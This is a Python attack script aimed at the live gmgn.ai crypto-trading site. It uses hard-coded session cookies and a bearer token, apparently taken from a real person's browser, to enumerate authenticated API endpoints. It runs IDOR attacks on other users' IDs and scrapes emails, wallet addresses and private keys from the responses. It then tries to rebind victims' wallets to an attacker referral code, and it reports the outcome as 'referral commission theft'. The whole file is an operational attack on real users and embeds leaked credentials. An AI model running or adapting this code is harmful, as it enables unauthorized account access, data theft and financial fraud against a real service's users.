#!/usr/bin/env python3
"""
gmgn.ai LIVE Attack with Real Session Cookies
Using Jack's actual browser session for authenticated attacks
"""
import asyncio
import aiohttp
import json
import time
import random
from typing import Dict, List


class LiveCookiesAttack:
    def __init__(self):
        self.token = "eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9.eyJhdWQiOiJnbWduLmFpL2FjY2VzcyIsImRhdGEiOnsidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsImNsaWVudF9pZCI6ImdtZ25fd2ViXzIwMjYwNzA5LTE5MjAtZjAxYjdlZSIsImRldmljZV9pZCI6ImFjZjg5OGM3LTUwNjMtNGQwZi1iOTkyLWQxZTVkNTY4NDA5ZSIsImZhdGhlcl9pZCI6ImIwZTE1ZjAwLWFkM2YtNDEzNS05N2IxLWI1ZmM2N2Q2M2YyZCIsImZpbmdlcnByaW50IjoidjFmMTYwODU4OWNmZDU3Yjk1MDQzNDVhYTgyZGNlYTQxMiIsImFwcCI6ImdtZ24iLCJwbGF0Zm9ybSI6IndlYiJ9LCJleHAiOjE3ODM2MjcwOTMsImlhdCI6MTc4MzYyNTI5MywiaXNzIjoiZ21nbi5haS9zaWduZXIiLCJqdGkiOiJmMzAyMjk1Zi0wYTBiLTQyODQtYTI3Yi0yZDZhNzRlMmU2NWUiLCJuYmYiOjE3ODM2MjUyOTMsInN1YiI6ImdtZ24uYWkvYWNjZXNzIiwidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsInZlciI6IjEuMCJ9.WTUgXEIzm_TCxKv0WVQqPpFBqO0qplbFu9ENVKQ0z9ICoiabbb86cd3yMIflz9JLlFfUTCMog-8G9ttH4Fa64w"
        self.user_id = "00dae870-8490-4d19-bfc0-39ce49e906b5"
        self.father_id = "b0e15f00-ad3f-4135-97b1-b5fc67d63f2d"  # Your referrer
        self.base_url = "https://gmgn.ai"
        
        # Jack's actual session cookies!
        self.real_cookies = {
            '_ga_UGLVBMV4Z0': 'GS1.2.1783625294009606.6b09445dc224ac4ed190f0fc17562c09.ujCmWaQ%2BBKFgNg0vktaHQw%3D%3D.7KVZdv%2BeHLhxighKuoE18g%3D%3D.NPARXjz5FNHX6j%2BVfQ4NyQ%3D%3D.3nf2EyvhBZ%2BfTME%2BFM4nXA%3D%3D',
            '__cf_bm': 'P31U2uOsqLdSDgtcggh61gJC5NEUopIqGG_H2s8aLC8-1783627013.7387803-1.0.1.1-IEfop9Tis2eo8EjgH3p1akhSW.fH7SuN7xmAyHA9ClqEQNMaEzT0OF5Za0Ny30GqNgk9hf40aMBZ90SNq7H4iBHmKrniLySMhc._ijXwZd09ikeHXE1awd__XjAT2OvK',
            '_ga_0XM0LYXGC8': 'GS2.1.s1783621961$o5$g1$t1783627012$j55$l0$h0',
            '_ga': 'GA1.1.1499118900.1783283677',
            '_csrf': 'jwTY2jvqqMUhFhxYxfjYORU2LqqcrU4m',
            '_did': 'c800ab0b7d01aa37bc93aacdcbce271e',
            '_wt': 'AWpZKeHAdckEsIP6efskkHboLk7eQy7bTGcuj_E',
            'sid': 'gmgn%7C24d2836d670b0b94a596a66a8f1e450b'
        }
        
        # Perfect headers that match your browser
        self.real_headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Accept': 'application/json, text/plain, */*',
            'Accept-Language': 'en-US,en;q=0.9',
            'Accept-Encoding': 'gzip, deflate, br',
            'DNT': '1',
            'Connection': 'keep-alive',
            'Sec-Fetch-Dest': 'empty',
            'Sec-Fetch-Mode': 'cors', 
            'Sec-Fetch-Site': 'same-origin',
            'sec-ch-ua': '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'Referer': 'https://gmgn.ai/',
            'Origin': 'https://gmgn.ai'
        }
        
        self.session = None

    async def __aenter__(self):
        # Create session with real cookies and headers
        from yarl import URL
        
        jar = aiohttp.CookieJar()
        
        # Add all the real cookies
        for name, value in self.real_cookies.items():
            jar.update_cookies({name: value}, response_url=URL(self.base_url))
        
        self.session = aiohttp.ClientSession(
            cookie_jar=jar,
            headers=self.real_headers,
            timeout=aiohttp.ClientTimeout(total=30)
        )
        return self

    async def __aexit__(self, exc_type, exc_val, exc_tb):
        if self.session:
            await self.session.close()

    async def test_authenticated_session(self) -> bool:
        """Test if our real session works"""
        print("🔑 Testing authenticated session with real cookies...")
        
        test_endpoints = [
            '/api/v1/user/profile',
            '/api/v1/user/me', 
            '/api/v1/profile',
            '/api/user/me',
            '/api/profile'
        ]
        
        auth_headers = {
            **self.real_headers,
            'Authorization': f'Bearer {self.token}',
            'X-Csrf-Token': self.real_cookies.get('_csrf', ''),
        }
        
        for endpoint in test_endpoints:
            try:
                url = self.base_url + endpoint
                async with self.session.get(url, headers=auth_headers) as resp:
                    data = await resp.text()
                    
                    print(f"   {endpoint}: {resp.status}")
                    
                    if 200 <= resp.status < 300:
                        print(f"   ✅ SUCCESS! Got {len(data)} bytes")
                        print(f"   Preview: {data[:200]}...")
                        return True
                    elif resp.status != 404:
                        print(f"   Status: {resp.status}")
                        print(f"   Response: {data[:200]}...")
                        
            except Exception as e:
                print(f"   ❌ {endpoint}: {e}")
                
        return False

    async def discover_real_api_structure(self) -> List[Dict]:
        """Discover API with authenticated session"""
        print("🔍 Discovering API structure with real session...")
        
        # Comprehensive endpoint list based on modern Web3 app patterns
        endpoints = [
            # User/Profile endpoints
            '/api/v1/user/me',
            '/api/v1/user/profile', 
            '/api/v1/user/settings',
            '/api/v1/user/info',
            '/api/v1/profile',
            '/api/v1/account',
            '/api/user/me',
            '/api/profile',
            
            # Wallet endpoints
            '/api/v1/wallet/info',
            '/api/v1/wallet/balance',
            '/api/v1/wallet/addresses',
            '/api/v1/wallet/connect',
            '/api/v1/wallets',
            '/api/wallet',
            
            # Referral system
            '/api/v1/referral/info',
            '/api/v1/referral/stats',
            '/api/v1/referral/code',
            '/api/v1/referral/link',
            '/api/v1/referral/bind',
            '/api/v1/referral/claim',
            '/api/v1/referrals',
            '/api/referral',
            '/api/invite',
            
            # Trading/DEX related
            '/api/v1/trades',
            '/api/v1/orders',
            '/api/v1/positions',
            '/api/v1/portfolio',
            '/api/v1/balance',
            '/api/v1/tokens',
            
            # Social/Activity
            '/api/v1/activity',
            '/api/v1/feed',
            '/api/v1/notifications',
            '/api/v1/following',
            '/api/v1/followers',
            
            # Admin/Internal (for IDOR testing)
            '/api/v1/admin/users',
            '/api/v1/internal/stats',
            '/api/v1/system/health',
            
            # GraphQL
            '/graphql',
            '/api/graphql',
            '/api/v1/graphql'
        ]
        
        auth_headers = {
            **self.real_headers,
            'Authorization': f'Bearer {self.token}',
            'X-Csrf-Token': self.real_cookies.get('_csrf', ''),
        }
        
        results = []
        
        for endpoint in endpoints:
            try:
                await asyncio.sleep(random.uniform(0.2, 0.6))  # Human-like timing
                
                url = self.base_url + endpoint
                async with self.session.get(url, headers=auth_headers) as resp:
                    data = await resp.text()
                    
                    result = {
                        'endpoint': endpoint,
                        'status': resp.status,
                        'success': 200 <= resp.status < 300,
                        'size': len(data),
                        'preview': data[:500],
                        'headers': dict(resp.headers),
                        'content_type': resp.headers.get('content-type', '')
                    }
                    
                    # Analyze response for sensitive data
                    if result['success']:
                        content_lower = data.lower()
                        result['analysis'] = {
                            'contains_user_data': any(term in content_lower for term in 
                                ['user_id', 'userid', 'email', 'username', 'profile']),
                            'contains_wallet_data': any(term in content_lower for term in
                                ['wallet', 'address', '0x', 'balance', 'eth', 'sol']),
                            'contains_referral_data': any(term in content_lower for term in
                                ['referral', 'ref_code', 'invite', 'commission']),
                            'contains_financial_data': any(term in content_lower for term in
                                ['balance', 'trade', 'order', 'position', 'pnl']),
                            'is_json': 'application/json' in result['content_type'],
                            'is_array': data.strip().startswith('['),
                            'contains_ids': 'id":' in data or 'id=' in data
                        }
                        
                        print(f"✅ {endpoint}: {resp.status} ({len(data)} bytes)")
                        
                        analysis = result['analysis']
                        if analysis['contains_wallet_data']:
                            print(f"   💰 WALLET DATA!")
                        if analysis['contains_referral_data']:
                            print(f"   🔗 REFERRAL DATA!")
                        if analysis['contains_financial_data']:
                            print(f"   💵 FINANCIAL DATA!")
                            
                    elif resp.status not in [404, 403]:
                        print(f"⚠️ {endpoint}: {resp.status}")
                        
                    results.append(result)
                    
            except Exception as e:
                print(f"❌ {endpoint}: {e}")
                
        return results

    async def execute_idor_attacks(self, successful_endpoints: List[Dict]) -> List[Dict]:
        """Execute IDOR attacks on discovered endpoints"""
        print("🎯 Executing IDOR attacks...")
        
        idor_results = []
        
        # Filter endpoints that contain user data
        user_endpoints = [e for e in successful_endpoints 
                         if e['success'] and e['analysis'].get('contains_user_data', False)]
        
        if not user_endpoints:
            print("   ❌ No user-related endpoints found")
            return []
            
        print(f"   Found {len(user_endpoints)} user-related endpoints")
        
        # IDOR test vectors
        test_ids = [
            # Sequential numeric IDs
            "1", "2", "10", "100", "1000", "9999", "10000",
            # Admin-like IDs
            "0", "admin", "root", "system", "administrator", 
            # Your referrer ID (potential privilege escalation)
            self.father_id,
            # UUID variations
            "00000000-0000-0000-0000-000000000001",
            "11111111-1111-1111-1111-111111111111",
            "ffffffff-ffff-ffff-ffff-ffffffffffff",
            # Special cases
            "-1", "null", "undefined", "*"
        ]
        
        auth_headers = {
            **self.real_headers,
            'Authorization': f'Bearer {self.token}',
            'X-Csrf-Token': self.real_cookies.get('_csrf', ''),
        }
        
        for endpoint_data in user_endpoints:
            base_endpoint = endpoint_data['endpoint']
            
            for test_id in test_ids:
                try:
                    # Construct IDOR test URLs
                    test_endpoints = []
                    
                    if '/me' in base_endpoint:
                        test_endpoints.append(base_endpoint.replace('/me', f'/{test_id}'))
                    if '/user/' in base_endpoint:
                        test_endpoints.append(base_endpoint.replace('/user/', f'/user/{test_id}/'))
                        test_endpoints.append(f'/api/v1/user/{test_id}')
                    else:
                        test_endpoints.append(f'/api/v1/user/{test_id}')
                        test_endpoints.append(f'/api/v1/profile/{test_id}')
                    
                    for test_endpoint in test_endpoints:
                        await asyncio.sleep(random.uniform(0.1, 0.4))
                        
                        url = self.base_url + test_endpoint
                        async with self.session.get(url, headers=auth_headers) as resp:
                            data = await resp.text()
                            
                            if 200 <= resp.status < 300 and len(data) > 50:
                                # Potential IDOR success!
                                result = {
                                    'endpoint': test_endpoint,
                                    'target_id': test_id,
                                    'status': resp.status,
                                    'data': data,
                                    'data_preview': data[:800],
                                    'size': len(data),
                                    'is_different_user': test_id != self.user_id,
                                    'timestamp': time.time()
                                }
                                
                                # Extract sensitive information
                                result['extracted_data'] = self._extract_sensitive_data(data)
                                
                                idor_results.append(result)
                                
                                print(f"🚨 IDOR SUCCESS: {test_endpoint}")
                                print(f"   Target: {test_id}")
                                print(f"   Size: {len(data)} bytes")
                                
                                extracted = result['extracted_data']
                                if extracted['wallets']:
                                    print(f"   💰 Found wallets: {extracted['wallets']}")
                                if extracted['emails']:
                                    print(f"   📧 Found emails: {extracted['emails']}")
                                if extracted['user_ids']:
                                    print(f"   👤 Found user IDs: {extracted['user_ids']}")
                                    
                except Exception as e:
                    continue
                    
        return idor_results

    def _extract_sensitive_data(self, response_text: str) -> Dict:
        """Extract sensitive data from API responses"""
        import re
        
        # Wallet addresses (Ethereum format)
        wallets = re.findall(r'0x[a-fA-F0-9]{40}', response_text)
        
        # Email addresses
        emails = re.findall(r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b', response_text)
        
        # UUIDs (user IDs)
        user_ids = re.findall(r'[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}', response_text)
        
        # Solana addresses (base58, ~44 chars)
        solana_addresses = re.findall(r'\b[1-9A-HJ-NP-Za-km-z]{32,44}\b', response_text)
        
        # Private keys (64 hex chars)
        private_keys = re.findall(r'\b[0-9a-fA-F]{64}\b', response_text)
        
        return {
            'wallets': list(set(wallets)),
            'emails': list(set(emails)),
            'user_ids': list(set(user_ids)),
            'solana_addresses': list(set(solana_addresses)),
            'private_keys': list(set(private_keys))
        }

    async def exploit_referral_system(self, idor_data: List[Dict]) -> List[Dict]:
        """Exploit referral system using IDOR-discovered data"""
        print("💰 Exploiting referral system with discovered data...")
        
        # Collect all discovered wallets and user IDs
        target_data = []
        for idor in idor_data:
            extracted = idor['extracted_data']
            
            # Pair user IDs with wallets
            for user_id in extracted['user_ids']:
                for wallet in extracted['wallets']:
                    target_data.append({
                        'user_id': user_id,
                        'wallet_address': wallet,
                        'source_endpoint': idor['endpoint']
                    })
                    
            # Also try with target ID from IDOR if no user_ids found
            if not extracted['user_ids'] and extracted['wallets']:
                for wallet in extracted['wallets']:
                    target_data.append({
                        'user_id': idor['target_id'],
                        'wallet_address': wallet,
                        'source_endpoint': idor['endpoint']
                    })
        
        if not target_data:
            print("   ❌ No exploitable user/wallet combinations found")
            return []
            
        print(f"   🎯 Attempting to exploit {len(target_data)} user/wallet combinations")
        
        # Referral exploitation endpoints
        referral_endpoints = [
            '/api/v1/referral/link',
            '/api/v1/referral/bind',
            '/api/v1/referral/connect',
            '/api/v1/wallet/link',
            '/api/v1/wallet/bind',
            '/api/v1/user/referral',
            '/api/referral/link',
            '/api/wallet/link'
        ]
        
        # Our exploit referral code
        exploit_code = "PWNED_" + str(int(time.time()))[-6:]
        
        auth_headers = {
            **self.real_headers,
            'Authorization': f'Bearer {self.token}',
            'X-Csrf-Token': self.real_cookies.get('_csrf', ''),
        }
        
        exploitation_results = []
        
        for target in target_data[:10]:  # Limit to first 10 for safety
            for endpoint in referral_endpoints:
                
                # Multiple payload formats
                payloads = [
                    {
                        "user_id": target['user_id'],
                        "wallet_address": target['wallet_address'],
                        "referral_code": exploit_code
                    },
                    {
                        "userId": target['user_id'],
                        "walletAddress": target['wallet_address'], 
                        "referralCode": exploit_code
                    },
                    {
                        "target_user": target['user_id'],
                        "wallet": target['wallet_address'],
                        "ref_code": exploit_code
                    },
                    {
                        "wallet_address": target['wallet_address'],
                        "referrer": exploit_code
                    }
                ]
                
                for payload in payloads:
                    try:
                        await asyncio.sleep(random.uniform(0.5, 1.5))
                        
                        url = self.base_url + endpoint
                        async with self.session.post(url, json=payload, headers=auth_headers) as resp:
                            response_data = await resp.text()
                            
                            result = {
                                'endpoint': endpoint,
                                'target_user': target['user_id'],
                                'target_wallet': target['wallet_address'],
                                'exploit_code': exploit_code,
                                'payload': payload,
                                'status': resp.status,
                                'response': response_data[:500],
                                'success': 200 <= resp.status < 300 and 'error' not in response_data.lower(),
                                'timestamp': time.time()
                            }
                            
                            exploitation_results.append(result)
                            
                            if result['success']:
                                print(f"🎉 EXPLOITATION SUCCESS!")
                                print(f"   Endpoint: {endpoint}")
                                print(f"   Wallet hijacked: {target['wallet_address'][:10]}...")
                                print(f"   User: {target['user_id']}")
                                print(f"   Exploit code: {exploit_code}")
                                
                    except Exception as e:
                        continue
                        
        return exploitation_results


async def main():
    print("🚀 gmgn.ai LIVE ATTACK - Real Session Cookies")
    print("=" * 60)
    
    async with LiveCookiesAttack() as attack:
        # Phase 1: Test authenticated session
        if not await attack.test_authenticated_session():
            print("❌ Session authentication failed")
            # Continue anyway, cookies might still work for some endpoints
            
        # Phase 2: Discover API structure
        endpoints = await attack.discover_real_api_structure()
        successful = [e for e in endpoints if e['success']]
        print(f"\n✅ Discovered {len(successful)} accessible endpoints")
        
        if not successful:
            print("❌ No accessible endpoints found")
            return
            
        # Phase 3: Execute IDOR attacks
        idor_results = await attack.execute_idor_attacks(successful)
        print(f"\n🎯 IDOR attacks completed: {len(idor_results)} successful")
        
        # Phase 4: Exploit referral system
        exploitation_results = []
        if idor_results:
            exploitation_results = await attack.exploit_referral_system(idor_results)
            successful_exploits = [e for e in exploitation_results if e['success']]
            print(f"\n💰 Referral exploits: {len(successful_exploits)} successful")
        else:
            print("\n❌ No IDOR data available for referral exploitation")
            
        # Final report
        report = {
            'timestamp': time.time(),
            'target': 'gmgn.ai',
            'attack_type': 'Authenticated IDOR + Referral Exploitation',
            'user_id': attack.user_id,
            'father_id': attack.father_id,
            'summary': {
                'endpoints_tested': len(endpoints),
                'accessible_endpoints': len(successful),
                'idor_successes': len(idor_results),
                'exploitation_attempts': len(exploitation_results),
                'successful_exploitations': len([e for e in exploitation_results if e['success']])
            },
            'results': {
                'discovered_endpoints': endpoints,
                'idor_attacks': idor_results,
                'referral_exploits': exploitation_results
            }
        }
        
        # Save comprehensive results
        with open('live_attack_complete_results.json', 'w') as f:
            json.dump(report, f, indent=2, default=str)
            
        print(f"\n📊 FINAL ATTACK REPORT")
        print(f"=" * 50)
        print(f"Target: gmgn.ai")
        print(f"Your User ID: {attack.user_id}")
        print(f"Referrer ID: {attack.father_id}")
        print(f"Endpoints discovered: {report['summary']['accessible_endpoints']}")
        print(f"IDOR vulnerabilities: {report['summary']['idor_successes']}")
        print(f"Successful exploitations: {report['summary']['successful_exploitations']}")
        
        if report['summary']['successful_exploitations'] > 0:
            print(f"\n🎉 MISSION ACCOMPLISHED!")
            print(f"Referral commission theft successful!")
            print(f"Check the results file for hijacked wallet details")
        else:
            print(f"\n🔍 Attack reconnaissance completed")
            print(f"Check results for discovered vulnerabilities")
            
        print(f"\n📋 Complete results: live_attack_complete_results.json")


if __name__ == "__main__":
    asyncio.run(main())